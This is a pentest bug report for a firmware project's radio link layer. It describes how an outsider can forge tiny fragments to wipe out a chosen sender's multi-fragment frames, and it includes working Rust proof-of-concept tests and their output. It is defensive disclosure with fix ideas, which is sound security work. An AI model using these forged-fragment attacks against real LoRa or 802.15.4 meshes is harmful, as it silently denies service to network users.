---
# wf-j3dp
title: 'fix(link-utils): an outsider loses any sender''s fragmented frames with one forged 5-byte fragment'
status: todo
type: bug
priority: normal
tags:
    - found-by::pentest
    - agent::firmware
created_at: 2027-01-01T13:46:16Z
updated_at: 2027-01-01T13:46:16Z
---

**Attacker:** an outsider in radio range, with no certificate and no key. They need a radio that can send on the victim's medium (a raw LoRa PHY at the mesh's parameters, or an 802.15.4 radio on its channel). They also need the victim's plaintext link header, which they copy off the air: `net_id` and `src_id` on LoRa, the MAC header on 802.15.4. The fragment's `msg_id` is a per-sender counter that goes up by one per frame (`libs/lora-link/src/link.rs:103-104`), so the next one is known in advance.

**Impact:** the attacker loses any chosen sender's multi-fragment frame at every receiver in range, for as long as they keep at it. A multi-fragment frame is anything over 250 B on LoRa or over 114 B on 802.15.4, which includes a full-certificate OGM (~250-260 B, `libs/ieee802154/CLAUDE.md`, `libs/lora-link/CLAUDE.md`). There are two ways:

- **Reactive:** after hearing fragment 0, send one 5-byte LoRa frame (11 B on 802.15.4) with the same key and a different `count`. The receiver resets the slot and delivers a 0-byte "frame". The rest of the victim's fragments then wait in a new slot that never completes. That is 5 B on air against the victim's 310 B.
- **Pre-emptive, with no timing:** before the victim sends, send fragment 0 of the victim's *next* `msg_id` with the right `count` and junk in it. The first copy of an index wins, so the victim's real fragment 0 is dropped as a "duplicate fragment index". The frame that completes carries the attacker's bytes in its first 250 B, and the signature check or the parse then drops it.

No alarm fires and nothing is counted, so on the receiver the loss looks like bad RF. The reassembled content's signature still prevents misattribution: this is loss, not forgery.

**Proof of concept:** run against `0482b6d9` (origin/main). Both are host tests that drive the real `build_fragment` → `accept_fragment` path, with no debug flag or test-only constructor. Put the first file at `libs/lora-link/tests/pentest_poc.rs` (the directory does not exist yet) and run `cargo test -p lora-link --test pentest_poc -- --nocapture --test-threads 1`:

```rust
//! Proof of concept for wf-j3dp on the raw-LoRa framing.
use interfaces::link::LinkMetrics;
use lora_link::*;

const NET: u8 = 0x2a;
const VICTIM: u16 = 0x0107;

fn victim_fragments(msg_id: u8, frame: &[u8]) -> Vec<Vec<u8>> {
    let count = fragment_count(frame.len()).unwrap();
    (0..count)
        .map(|index| {
            let mut out = [0u8; MAX_FRAME_LEN];
            let spec = FragmentSpec { msg_id, index, count };
            let n = build_fragment(NET, VICTIM, frame, spec, &mut out).unwrap();
            out[..n].to_vec()
        })
        .collect()
}

fn deliver(rx: &mut LoraReassembler, air: &[Vec<u8>]) -> Vec<Vec<u8>> {
    let mut got = Vec::new();
    for pkt in air {
        let mut out = [0u8; MAX_REASSEMBLED_LEN];
        if let Some((n, _)) = accept_fragment(rx, NET, pkt, LinkMetrics::default(), &mut out) {
            got.push(out[..n].to_vec());
        }
    }
    got
}

fn frame() -> Vec<u8> {
    (0..300u32).map(|i| (i * 7) as u8).collect()
}

#[test]
fn baseline_victim_frame_is_delivered() {
    let frags = victim_fragments(9, &frame());
    assert_eq!(frags.len(), 2);
    let got = deliver(&mut LoraReassembler::new(), &frags);
    assert_eq!(got, vec![frame()]);
    println!("baseline: delivered 1 frame of {} B from {} fragments", got[0].len(), frags.len());
}

#[test]
fn reactive_count_reset_kills_the_frame() {
    let frags = victim_fragments(9, &frame());
    // Copy net_id, src_id and msg_id from the fragment just heard, and answer
    // with count=1, index=0 and no body: 5 bytes on air.
    let forged = vec![NET, (VICTIM >> 8) as u8, VICTIM as u8, frags[0][3], 0x01];
    let air = vec![frags[0].clone(), forged.clone(), frags[1].clone()];
    let got = deliver(&mut LoraReassembler::new(), &air);
    println!(
        "reactive: forged {} B vs victim {} B; delivered lengths {:?}",
        forged.len(),
        frags.iter().map(Vec::len).sum::<usize>(),
        got.iter().map(Vec::len).collect::<Vec<_>>()
    );
    assert!(!got.contains(&frame()), "victim frame must be lost");
}

#[test]
fn preemptive_first_fragment_poisons_the_frame() {
    // No timing: msg_id is a per-sender counter, so send fragment 0 of the
    // victim's *next* message first, with junk in it.
    let next = 10u8;
    let frags = victim_fragments(next, &frame());
    let mut junk = vec![NET, (VICTIM >> 8) as u8, VICTIM as u8, next, 0x02];
    junk.extend(std::iter::repeat_n(0xee, FRAG_PAYLOAD));
    let air = vec![junk, frags[0].clone(), frags[1].clone()];
    let got = deliver(&mut LoraReassembler::new(), &air);
    println!(
        "preemptive: delivered {} frame(s); equals victim's: {}; first 4 B {:02x?}",
        got.len(),
        got.first() == Some(&frame()),
        got.first().map(|g| &g[..4])
    );
    assert!(!got.contains(&frame()), "victim frame must be lost");
}
```

Output:

```text
test baseline_victim_frame_is_delivered ... baseline: delivered 1 frame of 300 B from 2 fragments
test preemptive_first_fragment_poisons_the_frame ... preemptive: delivered 1 frame(s); equals victim's: false; first 4 B Some([ee, ee, ee, ee])
test reactive_count_reset_kills_the_frame ... reactive: forged 5 B vs victim 310 B; delivered lengths [0]
test result: ok. 3 passed; 0 failed
```

The same reactive forgery works on 802.15.4. Put this at `libs/ieee802154/tests/pentest_poc.rs` and run `cargo test -p ieee802154 --test pentest_poc -- --nocapture`:

```rust
//! Proof of concept for wf-j3dp on the 802.15.4 framing.
use ieee802154::*;
use interfaces::link::LinkMetrics;

#[test]
fn reactive_count_reset_kills_the_frame() {
    let frame: Vec<u8> = (0..300u32).map(|i| (i * 7) as u8).collect();
    let count = fragment_count(frame.len()).unwrap();
    let frags: Vec<Vec<u8>> = (0..count)
        .map(|index| {
            let mut out = [0u8; 127];
            let n = build_fragment(&frame, FragmentSpec { src_addr: 0x0107, seq: index as u8, msg_id: 9, index, count }, &mut out).unwrap();
            out[..n].to_vec()
        })
        .collect();
    // Forgery: the victim's own MAC header (copied off the air), then count=1, index=0, no body.
    let mut forged = frags[0][..HEADER_LEN].to_vec();
    forged.extend([9, 0x01]);
    let mut air = vec![frags[0].clone(), forged.clone()];
    air.extend(frags[1..].iter().cloned());
    let mut rx = Ieee802154Reassembler::new();
    let mut got = Vec::new();
    for pkt in &air {
        let mut out = [0u8; MAX_REASSEMBLED_LEN];
        if let Some((n, _)) = accept_fragment(&mut rx, pkt, LinkMetrics::default(), &mut out) {
            got.push(out[..n].to_vec());
        }
    }
    println!("802.15.4: {count} victim fragments, forged {} B; delivered lengths {:?}",
        forged.len(), got.iter().map(Vec::len).collect::<Vec<_>>());
    assert!(!got.contains(&frame));
}
```

```text
802.15.4: 3 victim fragments, forged 11 B; delivered lengths [0]
test reactive_count_reset_kills_the_frame ... ok
```

**Why it works:** `Reassembler::accept` (`libs/wayfinder-link-utils/src/lib.rs:268`). The key is only `(src addr, msg_id)`, both plaintext and forgeable. A fragment whose `count` differs from the slot's replaces the slot (`:319-327`, `Some(i) => … self.entries[i] = Reassembly::new(key, hdr.count)`, pinned as intended by `accept_mismatched_count_resets_slot`). A fragment index already held is kept and the new one dropped (`:347-353`, `if entry.have & bit == 0 … else "drop: duplicate fragment index"`). A `count = 1, index = 0` fragment with an empty body passes every check there and completes at once, delivering 0 bytes. `lora-link` (`accept_fragment`, `decode_fragment`) and `ieee802154` (the same pair) add nothing in front of it. The `src_id`-collision note in both crates' `CLAUDE.md` ("costs dropped frames, never misattributed ones") covers an accidental collision between two members. It does not consider an outsider who spoils a chosen sender's frames on purpose, and `net_id` is documented as "a filter, not a security boundary". Design 27 §5.9 (`docs/design/27-link-layer-encryption.md:815-817`, `Status: Proposed`, so not an accepted risk) does name fragment injection: it "can spoil one reassembly … a DoS on one frame and is already true of unauthenticated fragmentation". This finding goes beyond that sentence in three ways. It is sustained against a sender the attacker chooses, frame after frame, not one frame. The pre-emptive variant needs no timing at all, because the next `msg_id` is predictable. And nothing counts it, so the loss cannot be told from bad RF. Whether that is still tolerable is the owner's call, but §5.9's "one frame" understates it, and design 27's ICV would only turn the poisoned frame into a failed check: it does not stop the pre-emptive variant from winning the slot.

**Limits:**
- Shown at the reassembler through each crate's real receive functions, on the host. It is **not** shown over the air, and not on a running node (wl55 or nRF DK): no boards until 2027-01-02.
- Not shown: that a node whose full-certificate OGMs are all spoiled this way is never authenticated by its neighbours. That is the plausible worst case, and a sim run with an attacker fed the victim's headers would confirm or refute it.
- `rylr998` and `blue` share this `Reassembler`, but I did not run them. On `rylr998` the key's address is the one the sending module reports (`AT+ADDRESS`, settable by anyone with a module). On `blue` it is a 6-byte `Mac` embedded in each fragment, equally plaintext.
- It is cheaper than jamming (a few bytes, and pre-emptively no timing at all) and it raises no alarm, but it is still a denial of service that a jammer in the same range could also cause. Hence `normal` and not `high`.
- Fix ideas, for the owner to weigh:
  - never let a fragment with a different `count` discard a slot that has already received data;
  - on a duplicate index whose bytes differ, drop the whole reassembly (or keep both candidates), not the later copy;
  - refuse an empty final fragment when `count == 1`;
  - count these drops in a metric so a spoiled link stops looking like bad RF.

  None of these stops an attacker who can forge a whole frame, which only link-layer authentication (design 27) can do.

**Owner:** `agent::firmware`. The code is `libs/wayfinder-link-utils`, used by `lora-link`, `ieee802154`, `rylr998` and `blue`, all of which are the firmware-engineer's radio-driver lane.
